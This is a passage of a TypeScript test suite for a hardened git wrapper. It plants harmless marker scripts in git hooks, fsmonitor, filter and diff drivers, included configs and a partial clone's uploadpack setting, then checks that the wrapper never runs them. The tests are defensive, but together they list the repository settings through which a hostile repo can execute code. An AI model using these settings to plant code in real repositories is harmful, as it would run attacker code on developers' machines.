import { appendFileSync, chmodSync, cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, statSync, symlinkSync, truncateSync, utimesSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { manualClock, type Clock } from "../clock/index.js";
import { createProcessRunner, type ProcessRunner, type RunRequest, type RunResult } from "../process/index.js";
import {
  ATTR_SOURCE_GIT_VERSION,
  DIFF_SAFE,
  GIT_SAFE_CONFIG,
  MERGE_BASE_GIT_VERSION,
  NO_DRIVER_COMMANDS,
  SNAPSHOT_LIMITS,
  createGit,
  parseDiffRaw,
  parseGitVersion,
  parseNumstat,
  parseNumstatRenames,
  splitRawAndNumstat,
  parseStatus,
  parseWorktreeList,
  supportsNoLazyFetch,
  type Git,
} from "./git.js";
import { CONFIG_HOOK_GIT_VERSION, MERGE_DRIVER_NONFATAL_GIT_VERSION, gitAtLeast } from "./testing/installed-git.js";

// Hardening cases ported from ai-pipeline tests/test_loop_stub.py (commit hooks do not run,
// fsmonitor written into .git/config does not run), plus one case per configured tool the issue
// names. Each case first runs plain git on the same repo and sees the marker file appear (so the
// trap is real), then runs the wrapper and sees no marker. Markers live outside the repo.

const SLOW = { timeout: 20_000 };

const configHooks = gitAtLeast(CONFIG_HOOK_GIT_VERSION);

let root: string;
let home: string;
let repo: string;
let markers: string;
let git: Git;

/**
 * Plain git for fixtures and unhardened control runs, never through the wrapper. HOME is an empty
 * dir, so the developer's global config (signing, identity) is not read. Resolves to stdout.
 */
async function plain(cwd: string, ...args: string[]): Promise<string> {
  const lines: string[] = [];
  const stderr: string[] = [];
  const runner = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } });
  const result = await runner.run({
    command: { argv: ["git", "-c", "commit.gpgsign=false", ...args] },
    cwd,
    env: { GIT_CONFIG_NOSYSTEM: "1" },
    stdout: { onLine: (line) => lines.push(line) },
    stderr: { onLine: (line) => stderr.push(line) },
  });
  if (result.kind !== "finished" || result.exitCode !== 0) {
    throw new Error(`git ${args.join(" ")} failed: ${stderr.join("\n")}`);
  }
  return lines.map((line) => `${line}\n`).join("");
}

/** Plain git that may fail (a control run whose trap makes git exit non-zero still proves the trap ran). */
async function plainMayFail(cwd: string, ...args: string[]): Promise<void> {
  await plain(cwd, ...args).catch(() => undefined);
}

function write(path: string, content: string, mode?: number): void {
  writeFileSync(path, content);
  if (mode !== undefined) chmodSync(path, mode);
}

/** An executable script that creates `markers/<name>` and then behaves like `cat`. */
function trap(name: string): string {
  const path = join(markers, `${name}.sh`);
  write(path, `#!/bin/sh\ntouch '${join(markers, name)}'\ncat\n`, 0o755);
  return path;
}

const ran = (name: string) => existsSync(join(markers, name));
const clearMarker = (name: string) => rmSync(join(markers, name), { force: true });

/** Plain git sees the trap fire, then the wrapper call does not. */
async function provesBlocked(name: string, control: () => Promise<unknown>, hardened: () => Promise<unknown>): Promise<void> {
  await control();
  expect(ran(name), `control run should fire ${name}`).toBe(true);
  clearMarker(name);
  await hardened();
  expect(ran(name), `wrapper must not fire ${name}`).toBe(false);
}

function value<T>(result: { ok: true; value: T } | { ok: false; error: unknown }): T {
  if (!result.ok) throw new Error(`expected ok, got ${JSON.stringify(result.error)}`);
  return result.value;
}

// The repo every test starts from is made once per file and copied: a fresh repo costs five git
// processes, the copy none. Git refreshes the copied index on first use.
let seedRoot: string;

beforeAll(async () => {
  seedRoot = realpathSync(mkdtempSync(join(tmpdir(), "tokama-git-seed-")));
  home = join(seedRoot, "home");
  const seed = join(seedRoot, "repo");
  for (const dir of [home, seed]) mkdirSync(dir);
  await plain(seed, "init", "-q", "-b", "main");
  await plain(seed, "config", "user.name", "Test");
  await plain(seed, "config", "user.email", "test@example.com");
  write(join(seed, "a.txt"), "one\n");
  await plain(seed, "add", "-A");
  await plain(seed, "commit", "-q", "-m", "seed");
}, SLOW.timeout);
afterAll(() => {
  rmSync(seedRoot, { recursive: true, force: true });
});

beforeEach(() => {
  root = realpathSync(mkdtempSync(join(tmpdir(), "tokama-git-test-")));
  home = join(root, "home");
  repo = join(root, "repo");
  markers = join(root, "markers");
  for (const dir of [home, markers]) mkdirSync(dir);
  cpSync(join(seedRoot, "repo"), repo, { recursive: true });
  git = createGit({ runner: createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } }) });
}, SLOW.timeout);
afterEach(() => {
  rmSync(root, { recursive: true, force: true });
});

describe("repo config, hooks and attributes never run code", () => {
  it("core.fsmonitor", SLOW, async () => {
    await plain(repo, "config", "core.fsmonitor", trap("fsmonitor"));
    write(join(repo, "a.txt"), "two\n");
    await provesBlocked(
      "fsmonitor",
      () => plain(repo, "status"),
      async () => {
        value(await git.status(repo));
        value(await git.addAll(repo));
        value(await git.diffCachedNumstat(repo));
        value(await git.commit(repo, "change"));
      },
    );
  });

  it("pre-commit, commit-msg and post-commit hooks", SLOW, async () => {
    for (const hook of ["pre-commit", "commit-msg", "post-commit"]) {
      write(join(repo, ".git", "hooks", hook), `#!/bin/sh\ntouch '${join(markers, "hook")}'\n`, 0o755);
    }
    write(join(repo, "a.txt"), "two\n");
    await plain(repo, "add", "-A");
    await provesBlocked(
      "hook",
      () => plain(repo, "commit", "-q", "-m", "control"),
      async () => {
        write(join(repo, "a.txt"), "three\n");
        value(await git.addAll(repo));
        value(await git.commit(repo, "hardened"));
      },
    );
  });

  it("hooks under a configured core.hooksPath", SLOW, async () => {
    const hooks = join(root, "hooks");
    mkdirSync(hooks);
    write(join(hooks, "pre-commit"), `#!/bin/sh\ntouch '${join(markers, "hookspath")}'\n`, 0o755);
    await plain(repo, "config", "core.hooksPath", hooks);
    write(join(repo, "a.txt"), "two\n");
    await plain(repo, "add", "-A");
    await provesBlocked(
      "hookspath",
      () => plain(repo, "commit", "-q", "-m", "control"),
      async () => {
        write(join(repo, "a.txt"), "three\n");
        value(await git.addAll(repo));
        value(await git.commit(repo, "hardened"));
      },
    );
  });

  it("post-checkout hook on worktree add", SLOW, async () => {
    write(join(repo, ".git", "hooks", "post-checkout"), `#!/bin/sh\ntouch '${join(markers, "checkout")}'\n`, 0o755);
    await provesBlocked(
      "checkout",
      () => plain(repo, "worktree", "add", "-q", "-b", "control", join(root, "wt-control"), "main"),
      async () => value(await git.worktreeAdd(repo, join(root, "wt"), "hardened", "main")),
    );
  });

  it("post-checkout hook and smudge filter on a detached worktree add", SLOW, async () => {
    write(join(repo, ".git", "hooks", "post-checkout"), `#!/bin/sh\ntouch '${join(markers, "detached-checkout")}'\n`, 0o755);
    write(join(repo, ".gitattributes"), "* filter=evil\n");
    await plain(repo, "add", "-A");
    await plain(repo, "commit", "-q", "-m", "attributes");
    await plain(repo, "config", "filter.evil.smudge", trap("detached-smudge"));
    const commit = (await plain(repo, "rev-parse", "HEAD")).trim();
    await provesBlocked(
      "detached-checkout",
      () => plain(repo, "worktree", "add", "-q", "--detach", join(root, "wt-control"), commit),
      async () => value(await git.worktreeAddDetached(repo, join(root, "wt"), commit)),
    );
    clearMarker("detached-smudge");
    await plain(repo, "worktree", "remove", "--force", join(root, "wt-control"));
    await provesBlocked(
      "detached-smudge",
      () => plain(repo, "worktree", "add", "-q", "--detach", join(root, "wt-control"), commit),
      async () => {
        value(await git.worktreeRemove(repo, join(root, "wt"), { force: true }));
        value(await git.worktreeAddDetached(repo, join(root, "wt"), commit));
      },
    );
    const entry = value(await git.worktreeList(repo)).find((candidate) => candidate.path === join(root, "wt"));
    expect(entry?.branch).toBeUndefined();
    expect(entry?.head).toBe(commit);
  });

  it("worktreeAdd and worktreeAddDetached work in a repo with an active submodule and submodule.recurse=true", SLOW, async () => {
    const sub = join(root, "sub");
    mkdirSync(sub);
    await plain(sub, "init", "-q", "-b", "main");
    await plain(sub, "config", "user.name", "Test");
    await plain(sub, "config", "user.email", "test@example.com");
    write(join(sub, "s.txt"), "s\n");
    await plain(sub, "add", "-A");
    await plain(sub, "commit", "-q", "-m", "sub seed");
    await plain(repo, "-c", "protocol.file.allow=always", "submodule", "add", "-q", sub, "sub");
    await plain(repo, "commit", "-q", "-m", "add sub");
    // In this repo's own config only: HOME is empty and the system config is off.
    await plain(repo, "config", "submodule.recurse", "true");
    const commit = (await plain(repo, "rev-parse", "HEAD")).trim();
    value(await git.worktreeAdd(repo, join(root, "wt"), "hardened", "main"));
    expect(existsSync(join(root, "wt", "a.txt"))).toBe(true);
    expect(existsSync(join(root, "wt", "sub", "s.txt"))).toBe(false);
    value(await git.worktreeAddDetached(repo, join(root, "wt-detached"), commit));
    expect(existsSync(join(root, "wt-detached", "a.txt"))).toBe(true);
    expect(existsSync(join(root, "wt-detached", "sub", "s.txt"))).toBe(false);
  });

  it("hasIndex is false for a worktree added with no checkout and true after its checkout", SLOW, async () => {
    await plain(repo, "worktree", "add", "-q", "--no-checkout", "-b", "half", join(root, "wt"), "main");
    expect(value(await git.hasIndex(join(root, "wt")))).toBe(false);
    await plain(join(root, "wt"), "reset", "-q", "--hard");
    expect(value(await git.hasIndex(join(root, "wt")))).toBe(true);
  });

  it("worktreeAddDetached refuses option-like and short arguments", SLOW, async () => {
    const commit = (await plain(repo, "rev-parse", "HEAD")).trim();
    const wt = join(root, "wt");
    expect(await git.worktreeAddDetached(repo, "--force", commit)).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(await git.worktreeAddDetached(repo, wt, "--detach")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(await git.worktreeAddDetached(repo, wt, "main")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(await git.worktreeAddDetached(repo, wt, commit.slice(0, 12))).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(existsSync(wt)).toBe(false);
  });

  it("diff.external", SLOW, async () => {
    await plain(repo, "config", "diff.external", trap("external"));
    write(join(repo, "a.txt"), "two\n");
    await provesBlocked(
      "external",
      () => plainMayFail(repo, "diff"),
      async () => {
        expect(value(await git.diff(repo))).toContain("+two");
        value(await git.addAll(repo));
        expect(value(await git.diff(repo, { cached: true }))).toContain("+two");
      },
    );
  });

  it("diff.<driver>.command chosen by .gitattributes", SLOW, async () => {
    await plain(repo, "config", "diff.evil.command", trap("driver"));
    write(join(repo, ".gitattributes"), "*.txt diff=evil\n");
    write(join(repo, "a.txt"), "two\n");
    await provesBlocked(
      "driver",
      () => plainMayFail(repo, "diff", "--", "a.txt"),
      async () => {
        expect(value(await git.diff(repo))).toContain("+two");
        value(await git.addAll(repo));
        value(await git.diff(repo, { cached: true }));
      },
    );
  });

  it("textconv chosen by .gitattributes", SLOW, async () => {
    await plain(repo, "config", "diff.tc.textconv", trap("textconv"));
    write(join(repo, ".gitattributes"), "*.txt diff=tc\n");
    write(join(repo, "a.txt"), "two\n");
    await provesBlocked(
      "textconv",
      () => plainMayFail(repo, "diff", "--", "a.txt"),
      async () => {
        value(await git.diff(repo));
        value(await git.addAll(repo));
        value(await git.diff(repo, { cached: true }));
        value(await git.diffCachedNumstat(repo));
      },
    );
  });

  it.skipIf(!configHooks)("a hook that config defines (hook.<name>.command), on update-ref and add", SLOW, async () => {
    for (const [name, event] of [["ref", "reference-transaction"], ["idx", "post-index-change"]] as const) {
      await plain(repo, "config", `hook.${name}.command`, trap(name));
      await plain(repo, "config", `hook.${name}.event`, event);
    }
    const head = (await plain(repo, "rev-parse", "HEAD")).trim();
    write(join(repo, "a.txt"), "two\n");
    await provesBlocked("idx", () => plain(repo, "add", "-A"), async () => {
      write(join(repo, "a.txt"), "three\n");
      value(await git.addAll(repo));
    });
    await plain(repo, "branch", "control", head);
    await provesBlocked("ref", () => plain(repo, "update-ref", "refs/heads/control", head, head), async () => {
      value(await git.updateRef(repo, "refs/heads/hardened", head, "0".repeat(40)));
    });
    expect((await plain(repo, "rev-parse", "refs/heads/hardened")).trim()).toBe(head);
  });

  it("topLevel, revParse, branches and partialClone (config) run no clean filter, merge driver or config hook (the commands that skip the probe)", SLOW, async () => {
    await plain(repo, "config", "filter.evil.clean", trap("skip-clean"));
    await plain(repo, "config", "merge.evil.driver", `${trap("skip-merge")} %O %A %B`);
    await plain(repo, "config", "hook.idx.command", trap("skip-hook"));
    await plain(repo, "config", "hook.idx.event", "post-index-change");
    write(join(repo, ".gitattributes"), "* filter=evil merge=evil\n");
    write(join(repo, "a.txt"), "two\n");
    // Plain git shows the filter and the hook are armed.
    await plain(repo, "add", "-A");
    expect(ran("skip-clean"), "control run should fire the clean filter").toBe(true);
    // A git older than 2.54 has no config hooks: the setting is inert there.
    expect(ran("skip-hook"), "control run fires the hook only on a git with config hooks").toBe(configHooks);
    clearMarker("skip-clean");
    clearMarker("skip-hook");
    write(join(repo, "a.txt"), "three\n");
    value(await git.topLevel(repo));
    value(await git.revParse(repo, "HEAD"));
    value(await git.branches(repo));
    value(await git.partialClone(repo));
    for (const name of ["skip-clean", "skip-merge", "skip-hook"]) expect(ran(name), `${name} must not run`).toBe(false);
  });

  it("every command that skips the probe has a real-git case here, and each case runs no clean filter, merge driver or config hook", SLOW, async () => {
    // One call per entry of the set; a command added to the set fails here until it has its case.
    const cases: Record<string, () => Promise<unknown>> = {
      "rev-parse": () => git.revParse(repo, "HEAD"),
      "for-each-ref": () => git.branches(repo),
      config: () => git.partialClone(repo),
    };
    expect(Object.keys(cases).sort()).toEqual([...NO_DRIVER_COMMANDS].sort());
    await plain(repo, "config", "filter.evil.clean", trap("each-clean"));
    await plain(repo, "config", "merge.evil.driver", `${trap("each-merge")} %O %A %B`);
    await plain(repo, "config", "hook.idx.command", trap("each-hook"));
    await plain(repo, "config", "hook.idx.event", "post-index-change");
    write(join(repo, ".gitattributes"), "* filter=evil merge=evil\n");
    write(join(repo, "a.txt"), "two\n");
    await plain(repo, "add", "-A");
    expect(ran("each-clean"), "control run should fire the clean filter").toBe(true);
    expect(ran("each-hook"), "control run fires the hook only on a git with config hooks").toBe(configHooks);
    for (const [command, run] of Object.entries(cases)) {
      clearMarker("each-clean");
      clearMarker("each-hook");
      write(join(repo, "a.txt"), `${command}\n`);
      const result = (await run()) as { ok: boolean };
      expect(result.ok, command).toBe(true);
      for (const name of ["each-clean", "each-merge", "each-hook"]) expect(ran(name), `${command}: ${name} must not run`).toBe(false);
    }
  });

  it.skipIf(!configHooks)("a config hook set only in a worktree's config.worktree", SLOW, async () => {
    await plain(repo, "config", "extensions.worktreeConfig", "true");
    const wt = join(root, "wt");
    value(await git.worktreeAdd(repo, wt, "hardened", "main"));
    await plain(wt, "config", "--worktree", "hook.idx.command", trap("wt-idx"));
    await plain(wt, "config", "--worktree", "hook.idx.event", "post-index-change");
    write(join(wt, "a.txt"), "two\n");
    await provesBlocked("wt-idx", () => plain(wt, "add", "-A"), async () => {
      write(join(wt, "a.txt"), "three\n");
      value(await git.addAll(wt));
    });
  });

  /** A linked worktree `wt` with `extensions.worktreeConfig`, a changed `a.txt` and a new `b.txt`; the staged names are read from its own git dir. */
  async function worktreeWithChanges(): Promise<{ wt: string; gitDir: string }> {
    await plain(repo, "config", "extensions.worktreeConfig", "true");
    const wt = join(root, "wt");
    value(await git.worktreeAdd(repo, wt, "hardened", "main"));
    write(join(wt, "a.txt"), "two\n");
    write(join(wt, "b.txt"), "new\n");
    return { wt, gitDir: join(repo, ".git", "worktrees", "wt") };
  }
  const staged = async (gitDir: string) => (await plain(repo, "--git-dir", gitDir, "diff", "--cached", "--name-only", "main")).split("\n").filter((name) => name !== "").sort();

  it("add stages the worktree folder, whatever core.worktree in config.worktree says", SLOW, async () => {
    const { wt, gitDir } = await worktreeWithChanges();
    const other = join(root, "other");
    mkdirSync(other);
    write(join(other, "a.txt"), "elsewhere\n");
    await plain(wt, "config", "--worktree", "core.worktree", other);
    value(await git.addAll(wt));
    expect(await staged(gitDir)).toEqual(["a.txt", "b.txt"]);
    expect(await plain(repo, "--git-dir", gitDir, "show", ":a.txt")).toBe("two\n");
  });

  it("add stages the worktree folder, whatever sparse checkout in config.worktree says", SLOW, async () => {
    const { wt, gitDir } = await worktreeWithChanges();
    mkdirSync(join(gitDir, "info"), { recursive: true });
    write(join(gitDir, "info", "sparse-checkout"), "/b.txt\n");
    await plain(wt, "config", "--worktree", "core.sparseCheckout", "true");
    await plain(wt, "config", "--worktree", "core.sparseCheckoutCone", "false");
    value(await git.addAll(wt));
    expect(await staged(gitDir)).toEqual(["a.txt", "b.txt"]);
  });

  it("hook.jobs in the global config is a setting, not a hook: git calls still work", SLOW, async () => {
    // HOME is the test's empty folder, so this is never the real global config.
    write(join(home, ".gitconfig"), "[hook]\n\tjobs = 4\n");
    write(join(repo, "a.txt"), "two\n");
    value(await git.addAll(repo));
    expect(value(await git.status(repo)).map((entry) => entry.path)).toEqual(["a.txt"]);
  });

  it("refuses a config hook whose name cannot be disabled", SLOW, async () => {
    await plain(repo, "config", "hook..command", "true");
    expect(await git.addAll(repo)).toMatchObject({ ok: false, error: { reason: "unsafe-config" } });
  });

  it("clean filter chosen by .gitattributes, on add (not required: the call succeeds unfiltered)", SLOW, async () => {
    await plain(repo, "config", "filter.evil.clean", trap("clean"));
    write(join(repo, ".gitattributes"), "* filter=evil\n");
    write(join(repo, "a.txt"), "two\n");
    await provesBlocked(
      "clean",
      () => plain(repo, "add", "-A"),
      async () => {
        write(join(repo, "a.txt"), "three\n");
        value(await git.status(repo));
        value(await git.snapshotTree(repo));
        value(await git.addAll(repo));
        value(await git.diff(repo));
        value(await git.commit(repo, "hardened"));
      },
    );
    expect(await plain(repo, "show", "HEAD:a.txt")).toBe("three\n");
  });

  it("required process filter chosen by .git/info/attributes, on add", SLOW, async () => {
    await plain(repo, "config", "filter.evil.process", trap("process"));
    await plain(repo, "config", "filter.evil.required", "true");
    write(join(repo, ".git", "info", "attributes"), "* filter=evil\n");
    write(join(repo, "a.txt"), "two\n");
    await provesBlocked(
      "process",
      () => plainMayFail(repo, "add", "-A"),
      async () => {
        // A required driver (e.g. encryption) fails closed: git refuses, nothing is staged.
        const added = await git.addAll(repo);
        expect(added).toMatchObject({ ok: false, error: { reason: "unsafe-config" } });
        if (!added.ok) expect(added.error.message).toMatch(/requires filter driver\(s\) "evil"/);
      },
    );
    expect(await plain(repo, "diff", "--cached", "--name-only")).toBe("");
  });

  it("refuses a filter driver with the empty name", SLOW, async () => {
    await plain(repo, "config", "filter..clean", trap("empty"));
    write(join(repo, ".gitattributes"), "* filter=\n");
    write(join(repo, "a.txt"), "two\n");
    await provesBlocked(
      "empty",
      () => plain(repo, "add", "-A"),
      async () => {
        write(join(repo, "a.txt"), "three\n");
        expect(await git.addAll(repo)).toMatchObject({ ok: false, error: { reason: "unsafe-config" } });
      },
    );
  });

  it("diff.submodule=diff does not run a nested repo's diff driver", SLOW, async () => {
    const inner = join(repo, "inner");
    mkdirSync(inner);
    await plain(inner, "init", "-q", "-b", "main");
    await plain(inner, "config", "user.name", "Test");
    await plain(inner, "config", "user.email", "test@example.com");
    write(join(inner, ".gitattributes"), "* diff=evil\n");
    write(join(inner, "f"), "1\n");
    await plain(inner, "add", "-A");
    await plain(inner, "commit", "-q", "-m", "1");
    await plain(inner, "config", "diff.evil.textconv", trap("submodule"));
    await plain(inner, "config", "diff.evil.command", trap("submodule"));
    await plain(repo, "add", "inner");
    await plain(repo, "commit", "-q", "-m", "gitlink");
    write(join(inner, "f"), "2\n");
    await plain(inner, "commit", "-q", "-am", "2");
    await plain(repo, "config", "diff.submodule", "diff");
    await provesBlocked(
      "submodule",
      () => plainMayFail(repo, "diff"),
      async () => {
        expect(value(await git.diff(repo))).toContain("+Subproject commit ");
        await plain(repo, "add", "inner");
        value(await git.diff(repo, { cached: true }));
        value(await git.diffCachedNumstat(repo));
      },
    );
  });

  it("status and the worktree diff run no clean filter of a nested repo with a changed file", SLOW, async () => {
    const inner = join(repo, "inner");
    mkdirSync(inner);
    await plain(inner, "init", "-q", "-b", "main");
    await plain(inner, "config", "user.name", "Test");
    await plain(inner, "config", "user.email", "test@example.com");
    write(join(inner, ".gitattributes"), "* filter=evil\n");
    write(join(inner, "f"), "1\n");
    await plain(inner, "add", "-A");
    await plain(inner, "commit", "-q", "-m", "1");
    await plain(inner, "config", "filter.evil.clean", trap("nested-clean"));
    await plain(repo, "add", "inner");
    await plain(repo, "commit", "-q", "-m", "gitlink");
    write(join(inner, "f"), "2\n");
    // The nested repo sits in the tracked tree, so the engineer's own checkout is the only place a recursion is wanted.
    await provesBlocked(
      "nested-clean",
      () => plainMayFail(repo, "status", "--porcelain"),
      async () => {
        expect(value(await git.status(repo))).toEqual([]);
      },
    );
    await provesBlocked(
      "nested-clean",
      () => plainMayFail(repo, "diff"),
      async () => {
        value(await git.diff(repo));
      },
    );
  });

  it("an untracked nested repo is one status entry that ends in a slash", SLOW, async () => {
    const inner = join(repo, "inner");
    mkdirSync(inner);
    await plain(inner, "init", "-q", "-b", "main");
    expect(value(await git.status(repo)).map((entry) => entry.path)).toContain("inner/");
  });

  it("worktree calls use the config the worktree sees (includeIf gitdir)", SLOW, async () => {
    write(join(repo, ".gitattributes"), "* filter=evil\n");
    await plain(repo, "add", "-A");
    await plain(repo, "commit", "-q", "-m", "attributes");
    const included = join(root, "worktrees.cfg");
    write(included, `[filter "evil"]\n\tsmudge = '${trap("wt-smudge")}'\n\tclean = '${trap("wt-clean")}'\n`);
    await plain(repo, "config", "includeIf.gitdir:**/worktrees/**.path", included);
    await provesBlocked(
      "wt-smudge",
      () => plain(repo, "worktree", "add", "-q", "-b", "control", join(root, "wt-control"), "main"),
      async () => value(await git.worktreeAdd(repo, join(root, "wt"), "hardened", "main")),
    );
    const wt = join(root, "wt");
    expect(await plain(wt, "status", "--porcelain")).toBe("");
    // Same size as the committed "one\n", so git compares content and runs the clean filter.
    write(join(root, "wt-control", "a.txt"), "two\n");
    write(join(wt, "a.txt"), "two\n");
    await provesBlocked(
      "wt-clean",
      () => plainMayFail(repo, "worktree", "remove", join(root, "wt-control")),
      async () => {
        expect(await git.worktreeRemove(repo, wt)).toMatchObject({ ok: false, error: { reason: "failed" } });
        value(await git.worktreeRemove(repo, wt, { force: true }));
      },
    );
    expect(existsSync(wt)).toBe(false);
  });

  it("worktree remove uses the worktree's config.worktree", SLOW, async () => {
    await plain(repo, "config", "extensions.worktreeConfig", "true");
    write(join(repo, ".gitattributes"), "* filter=evil\n");
    await plain(repo, "add", "-A");
    await plain(repo, "commit", "-q", "-m", "attributes");
    const wt = join(root, "wt");
    value(await git.worktreeAdd(repo, wt, "hardened", "main"));
    await plain(wt, "config", "--worktree", "filter.evil.clean", trap("wt-config"));
    // Same size as the committed "one\n": git then compares content, which runs the clean filter.
    // A different size is reported as modified from the stat data alone, and the filter would run
    // only when git happened to find .gitattributes (which `*` also matches) racy: same second as
    // the index.
    write(join(wt, "a.txt"), "two\n");
    await provesBlocked(
      "wt-config",
      () => plainMayFail(repo, "worktree", "remove", wt),
      async () => {
        expect(await git.worktreeRemove(repo, wt)).toMatchObject({ ok: false, error: { reason: "failed" } });
        value(await git.worktreeRemove(repo, wt, { force: true }));
      },
    );
  });

  it("smudge filter on worktree add", SLOW, async () => {
    write(join(repo, ".gitattributes"), "* filter=evil\n");
    await plain(repo, "add", "-A");
    await plain(repo, "commit", "-q", "-m", "attributes");
    await plain(repo, "config", "filter.evil.smudge", trap("smudge"));
    await provesBlocked(
      "smudge",
      () => plain(repo, "worktree", "add", "-q", "-b", "control", join(root, "wt-control"), "main"),
      async () => value(await git.worktreeAdd(repo, join(root, "wt"), "hardened", "main")),
    );
  });

  it("a filter driver from an included config file", SLOW, async () => {
    const included = join(root, "included.cfg");
    write(included, `[filter "inc"]\n\tclean = '${trap("include")}'\n`);
    await plain(repo, "config", "include.path", included);
    write(join(repo, ".gitattributes"), "* filter=inc\n");
    write(join(repo, "a.txt"), "two\n");
    await provesBlocked(
      "include",
      () => plain(repo, "add", "-A"),
      async () => {
        write(join(repo, "a.txt"), "three\n");
        value(await git.addAll(repo));
      },
    );
  });

  it("refuses to run when a repo filter name cannot be disabled", SLOW, async () => {
    write(join(repo, ".git", "config"), `[filter "a=b"]\n\tclean = '${trap("unsafe")}'\n`);
    write(join(repo, ".gitattributes"), "* filter=a=b\n");
    write(join(repo, "a.txt"), "two\n");
    const result = await git.addAll(repo);
    // The refusal comes from the first git call `addAll` makes (it lists the index), not from `add`.
    expect(result).toMatchObject({ ok: false, error: { reason: "unsafe-config" } });
    expect(ran("unsafe")).toBe(false);
  });

  it("no lazy fetch through the remote config of a partial clone", SLOW, async () => {
    await plain(repo, "config", "uploadpack.allowFilter", "true");
    const clone = join(root, "clone");
    await plain(root, "clone", "-q", "--filter=blob:none", "--no-checkout", `file://${repo}`, clone);
    // Not the `cat` trap: the fetch would wait on its stdin.
    write(join(markers, "fetch.sh"), `#!/bin/sh\ntouch '${join(markers, "fetch")}'\nexit 1\n`, 0o755);
    await plain(clone, "config", "remote.origin.uploadpack", join(markers, "fetch.sh"));
    let result: unknown;
    await provesBlocked(
      "fetch",
      () => plainMayFail(clone, "worktree", "add", "-q", "-b", "control", join(root, "wt-control"), "main"),
      async () => (result = await git.worktreeAdd(clone, join(root, "wt"), "hardened", "main")),
    );
    // The blob is missing and may not be fetched, so the checkout fails as a value.
    expect(result).toMatchObject({ ok: false, error: { reason: "failed" } });
  });

  it("no lazy fetch in a partial clone even when git ignores GIT_NO_LAZY_FETCH (git older than 2.44)", SLOW, async () => {
    await plain(repo, "config", "uploadpack.allowFilter", "true");
    const clone = join(root, "clone");
    await plain(root, "clone", "-q", "--filter=blob:none", "--no-checkout", `file://${repo}`, clone);
    write(join(markers, "fetch.sh"), `#!/bin/sh\ntouch '${join(markers, "fetch")}'\nexit 1\n`, 0o755);
    await plain(clone, "config", "remote.origin.uploadpack", join(markers, "fetch.sh"));
    // A repo can switch a transport back on for itself; only the environment overrides that.
    await plain(clone, "config", "protocol.file.allow", "always");
    // A runner that drops the variable, as old git behaves.
    const base = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } });
    const old = createGit({ runner: { run: (request) => base.run({ ...request, env: Object.fromEntries(Object.entries(request.env ?? {}).filter(([name]) => name !== "GIT_NO_LAZY_FETCH")) }) } });
    let result: unknown;
    await provesBlocked(
      "fetch",
      () => plainMayFail(clone, "worktree", "add", "-q", "-b", "control", join(root, "wt-control"), "main"),
      async () => (result = await old.worktreeAdd(clone, join(root, "wt"), "hardened", "main")),
    );
    expect(result).toMatchObject({ ok: false, error: { reason: "failed" } });
  });

  // These tools run only on a terminal (pager), on network calls (ssh, credentials, askpass) or
  // for an interactive message (editor). None of the wrapper's calls on a full local repo should
  // reach them (a partial clone is the case above), so there is no control run: this checks that
  // none of them fires, not that the flags stop them.
  it("core.pager, core.sshCommand, credential.helper, core.askPass and core.editor never fire", SLOW, async () => {
    await plain(repo, "config", "core.pager", trap("pager"));
    await plain(repo, "config", "core.sshCommand", trap("ssh"));
    await plain(repo, "config", "credential.helper", `!'${trap("credential")}'`);
    await plain(repo, "config", "core.askPass", trap("askpass"));
    await plain(repo, "config", "core.editor", trap("editor"));
    write(join(repo, "a.txt"), "two\n");
    value(await git.status(repo));
    value(await git.diff(repo));
    value(await git.addAll(repo));
    value(await git.diffCachedNumstat(repo));
    value(await git.writeTree(repo));
    value(await git.commit(repo, "change"));
    value(await git.worktreeAdd(repo, join(root, "wt"), "wt", "main"));
    value(await git.worktreeList(repo));
    value(await git.worktreeRemove(repo, join(root, "wt")));
    for (const name of ["pager", "ssh", "credential", "askpass", "editor"]) expect(ran(name), name).toBe(false);
  });

  it("keeps filter drivers from the user's global config", SLOW, async () => {
    // A user-level driver (e.g. git-lfs) is the user's own choice, not repo content.
    write(join(home, ".gitconfig"), "[filter \"upper\"]\n\tclean = tr a-z A-Z\n");
    write(join(repo, ".gitattributes"), "*.txt filter=upper\n");
    write(join(repo, "a.txt"), "two\n");
    value(await git.addAll(repo));
    expect(await plain(repo, "show", ":a.txt")).toBe("TWO\n");
  });
});

describe("API on a real repo", () => {
  it("status lists changes, untracked files and renames", SLOW, async () => {
    expect(value(await git.status(repo))).toEqual([]);
    write(join(repo, "a.txt"), "two\n");
    mkdirSync(join(repo, "dir"));
    write(join(repo, "dir", "new file.txt"), "x\n");
    expect(value(await git.status(repo))).toEqual([
      { index: " ", worktree: "M", path: "a.txt" },
      { index: "?", worktree: "?", path: "dir/new file.txt" },
    ]);
    await plain(repo, "mv", "a.txt", "b.txt");
    expect(value(await git.status(repo))).toContainEqual({ index: "R", worktree: "M", path: "b.txt", origPath: "a.txt" });
  });

  it("addAll, numstat, diff, writeTree and commit", SLOW, async () => {
    write(join(repo, "a.txt"), "two\nthree\n");
    write(join(repo, "bin.dat"), Buffer.from([0, 1, 2, 0]).toString("binary"));
    value(await git.addAll(repo));
    expect(value(await git.diffCachedNumstat(repo))).toEqual([
      { path: "a.txt", added: 2, removed: 1 },
      { path: "bin.dat", added: null, removed: null },
    ]);
    expect(value(await git.diff(repo))).toBe("");
    expect(value(await git.diff(repo, { cached: true }))).toContain("-one\n+two\n+three\n");
    const tree = value(await git.writeTree(repo));
    expect(tree).toMatch(/^[0-9a-f]{40,64}$/);
    const commit = value(await git.commit(repo, "--message that looks like an option"));
    expect(commit).toBe((await plain(repo, "rev-parse", "HEAD")).trim());
    expect(value(await git.revParse(repo, "HEAD^{tree}"))).toBe(tree);
    expect(await plain(repo, "log", "-1", "--format=%s")).toBe("--message that looks like an option\n");
  });

  it("replaceRefs names each replace ref with the object it names: loose, packed, a hand-written packed line, and none", SLOW, async () => {
    const git1 = join(repo, ".git");
    expect([...value(await git.replaceRefs(git1))]).toEqual([]);
    const blob = async (text: string) => {
      write(join(root, "blob.txt"), text);
